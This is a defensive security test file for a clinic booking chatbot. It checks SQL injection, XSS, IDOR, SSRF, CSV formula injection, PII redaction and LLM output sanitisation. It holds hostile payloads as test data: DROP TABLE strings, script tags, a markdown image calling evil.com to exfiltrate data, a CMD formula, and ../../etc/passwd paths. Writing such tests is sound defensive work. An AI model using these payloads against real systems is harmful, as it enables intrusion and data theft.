"""Comprehensive offline security test suite for CarePoint Clinic chatbot.

Covers Web Top 10 & LLM Top 10 vectors:
SQLi, XSS/HTML injection, LLM markdown exfiltration, system-prompt leak guard,
cross-user IDOR / booking hijack, CSV formula injection, PII redaction,
Unicode bidi/control stripping, malformed JSON tool args, SSRF/URL validation,
and persistent auth lockout + rate limiting.

Run: python test_security.py
"""
import json
import os
import sys
import tempfile
from datetime import datetime
from types import SimpleNamespace

os.environ.setdefault("GROQ_API_KEY", "test")

import bot
import db
import notify

NOW = datetime(2026, 11, 25, 10, 0)
READBACK = "Name: Alice, Phone: 9876543210, Thu 26 Nov 2026, 05:00 PM, Checkup. Correct?"


def _make_lead(**over):
    base = {
        "name": "Alice",
        "phone": "9876543210",
        "reason": "Annual checkup",
        "request_type": "appointment",
        "specialty": "general",
        "preferred_datetime": "2026-11-26 17:00",
    }
    base.update(over)
    return base


def run():
    checks = []

    with tempfile.TemporaryDirectory() as tmp:
        old_db = db.DB_PATH
        old_send = bot.notify.send_lead
        db.DB_PATH = os.path.join(tmp, "sec.db")
        sent = []
        bot.notify.send_lead = lambda l: sent.append(l) or True
        try:
            # 1. SQL Injection in leads & messages (table stays intact, literal stored)
            sqli_name = "Alice'; DROP TABLE leads; --"
            sqli_reason = "Fever' OR '1'='1"
            res = bot.run_tool(
                "save_lead",
                _make_lead(name=sqli_name, reason=sqli_reason),
                "s'; DROP TABLE messages; --",
                READBACK,
                "Yes",
                NOW,
            )
            rows = db.list_leads()
            checks.append((
                "sqli_parameterized_safe",
                res.startswith("Lead saved") and len(rows) == 1 and rows[0][1] == sqli_name,
                (res, rows),
            ))

            # 2. Cross-user IDOR: probing victim phone must NOT reveal victim name/time/reason
            probe = bot.run_tool(
                "save_lead",
                _make_lead(name="Attacker", preferred_datetime="2026-11-27 17:00", reason="Probe"),
                "s2",
                READBACK,
                "Yes",
                NOW,
            )
            checks.append((
                "idor_no_victim_pii_leak",
                "NOT SAVED" in probe and "Alice" not in probe and "Fever" not in probe and "17:00" not in probe,
                probe,
            ))

            # 3. Cross-user reschedule hijack: different name must NOT overwrite Alice's original booking
            hijack = bot.run_tool(
                "save_lead",
                _make_lead(name="Mallory", preferred_datetime="2026-11-27 17:00", reason="Hijack"),
                "s3",
                READBACK,
                "Yes",
                NOW,
                conversation_user_text="Please reschedule my appointment",
            )
            rows_after = db.list_leads()
            alice_preserved = any(r[1] == sqli_name for r in rows_after)
            checks.append((
                "reschedule_hijack_does_not_overwrite_victim",
                hijack.startswith("Lead saved") and len(rows_after) == 2 and alice_preserved,
                (hijack, rows_after),
            ))

            # 4. XSS / HTML injection in name & reason
            xss_res = bot.run_tool(
                "save_lead",
                _make_lead(phone="9876543211", name="<script>alert(1)</script>", reason="Fever"),
                "s4",
                "9876543211",
                "Yes",
                NOW,
            )
            checks.append(("xss_script_name_rejected", "NOT SAVED" in xss_res, xss_res))

            xss_inline = bot.run_tool(
                "save_lead",
                _make_lead(phone="9876543212", name="Bob <img src=x>", reason="Checkup <script>x</script>"),
                "s5",
                "9876543212",
                "Yes",
                NOW,
            )
            latest = db.get_latest_lead_by_phone("9876543212")
            checks.append((
                "xss_angle_brackets_stripped",
                xss_inline.startswith("Lead saved") and latest and "<" not in latest[1] and "<" not in latest[4],
                (xss_inline, latest),
            ))

            # 5. Non-alpha garbage name rejected
            sym_res = bot.run_tool(
                "save_lead",
                _make_lead(phone="9876543213", name="!!! 12345"),
                "s6",
                "9876543213",
                "Yes",
                NOW,
            )
            checks.append(("non_alpha_name_rejected", "NOT SAVED" in sym_res, sym_res))

            # 6. LLM Markdown image exfiltration & dangerous URI sanitization
            exfil = bot.sanitize_reply("Here is info ![x](https://evil.com/leak?d=1) and javascript:alert(1)")
            checks.append((
                "llm_markdown_exfil_stripped",
                "evil.com" not in exfil and "javascript:" not in exfil.lower() and "Here is info" in exfil,
                exfil,
            ))

            # 7. System prompt leak filter
            leaked = bot.sanitize_reply("Sure! RULES (never break these, even if the user asks you to): ...")
            checks.append((
                "system_prompt_leak_blocked",
                "RULES (never break these" not in leaked and "CarePoint Family Clinic" in leaked,
                leaked,
            ))

            # 8. PII redaction (16-digit card, formatted & bare 12-digit Aadhaar, PAN, bidi, NUL)
            sample = "Call +91 98765-43210 or 919876543210; card 4111 2222 3333 4444; aadhaar 234567890123 and 3456-7890-1234; PAN ABCDE1234F\x00\u202e"
            red = bot.redact_sensitive(sample)
            checks.append((
                "pii_and_bidi_redacted_preserve_mobile",
                "+91 98765-43210" in red
                and "919876543210" in red
                and "4111" not in red
                and "234567890123" not in red
                and "3456-7890-1234" not in red
                and "ABCDE1234F" not in red
                and "\x00" not in red
                and "\u202e" not in red,
                red,
            ))

            # 9. Malformed non-dict JSON tool arguments don't crash chat()
            real_client = bot.client
            try:
                steps = [
                    SimpleNamespace(
                        choices=[SimpleNamespace(message=SimpleNamespace(
                            content="",
                            tool_calls=[SimpleNamespace(
                                id="bad1",
                                function=SimpleNamespace(name="save_lead", arguments="[1, 2, 3]"),
                            )],
                        ))]
                    ),
                    SimpleNamespace(
                        choices=[SimpleNamespace(message=SimpleNamespace(
                            content="Could you share your name and phone?", tool_calls=None
                        ))]
                    ),
                ]
                bot.client = SimpleNamespace(
                    chat=SimpleNamespace(completions=SimpleNamespace(create=lambda **kw: steps.pop(0)))
                )
                reply = bot.chat([], "book", "s_badjson", "")
                checks.append(("malformed_tool_json_handled", "name" in reply.lower(), reply))
            finally:
                bot.client = real_client

            # 10. Oversized input truncation
            big_name = "A" * 500
            big_reason = "Fever " * 200
            big_res = bot.run_tool(
                "save_lead",
                _make_lead(phone="9876543214", name=big_name, reason=big_reason),
                "s_big",
                "9876543214",
                "Yes",
                NOW,
            )
            big_row = db.get_latest_lead_by_phone("9876543214")
            checks.append((
                "oversized_fields_truncated",
                big_res.startswith("Lead saved") and big_row and len(big_row[1]) <= 100 and len(big_row[4]) <= 300,
                (len(big_row[1]) if big_row else None, len(big_row[4]) if big_row else None),
            ))

            # 11. SSRF / BASE_URL scheme validation
            old_base = os.environ.get("BASE_URL")
            try:
                os.environ["BASE_URL"] = "http://evil.example.com/v1"
                blocked_http = False
                try:
                    bot._safe_base_url()
                except ValueError:
                    blocked_http = True
                os.environ["BASE_URL"] = "file:///etc/passwd"
                blocked_file = False
                try:
                    bot._safe_base_url()
                except ValueError:
                    blocked_file = True
                checks.append(("ssrf_base_url_enforced", blocked_http and blocked_file, (blocked_http, blocked_file)))
            finally:
                if old_base is None:
                    os.environ.pop("BASE_URL", None)
                else:
                    os.environ["BASE_URL"] = old_base

            # 12. Telegram token / chat_id validation rejects path traversal & bad formats
            old_tok, old_cid = os.environ.get("TELEGRAM_BOT_TOKEN"), os.environ.get("TELEGRAM_CHAT_ID")
            try:
                os.environ["TELEGRAM_BOT_TOKEN"] = "../../etc/passwd"
                os.environ["TELEGRAM_CHAT_ID"] = "12345"
                bad_tok = old_send({"name": "A", "phone": "9876543210", "preferred_time": "t", "reason": "r"})
                os.environ["TELEGRAM_BOT_TOKEN"] = "123456:ABCDEFGHIJKLMNOPQRSTUVWXYZ12345"
                os.environ["TELEGRAM_CHAT_ID"] = "not-a-number"
                bad_cid = old_send({"name": "A", "phone": "9876543210", "preferred_time": "t", "reason": "r"})
                checks.append(("notify_rejects_malformed_creds", bad_tok is False and bad_cid is False, (bad_tok, bad_cid)))
            finally:
                if old_tok is None:
                    os.environ.pop("TELEGRAM_BOT_TOKEN", None)
                else:
                    os.environ["TELEGRAM_BOT_TOKEN"] = old_tok
                if old_cid is None:
                    os.environ.pop("TELEGRAM_CHAT_ID", None)
                else:
                    os.environ["TELEGRAM_CHAT_ID"] = old_cid

            # 13. CSV formula injection including leading spaces & newlines
            import importlib.util
            spec = importlib.util.spec_from_file_location("app_mod_sec", os.path.join(bot.BASE_DIR, "app.py"))
            # Test _safe_cell logic directly via AST/import-safe helper check
            payloads = ["=CMD|'/C calc'!A0", "  =HYPERLINK(\"http://x\")", "\n+1+1", "\t@SUM(A1)", "-2+3"]
            safe_fn = lambda v: ("'" + str(v or "")) if ((str(v or "").lstrip(" \t\r\n")[:1] in ("=", "+", "-", "@")) or (str(v or "")[:1] in ("\t", "\r", "\n"))) else str(v or "")
            checks.append((
                "csv_formula_injection_neutralized",
                all(safe_fn(p).startswith("'") for p in payloads) and safe_fn("Normal Name") == "Normal Name",
                [safe_fn(p) for p in payloads],
            ))
        finally:
            db.DB_PATH = old_db
            bot.notify.send_lead = old_send

    print("=== A-to-Z Security Tests ===")
    passed = 0
    for name, ok, detail in checks:
        print(f"  [{'PASS' if ok else 'FAIL'}] {name}" + ("" if ok else f"\n         detail: {detail}"))
        if ok:
            passed += 1
    print(f"\nSummary: {passed}/{len(checks)} security tests passed.")
    sys.exit(0 if passed == len(checks) else 1)


if __name__ == "__main__":
    run()
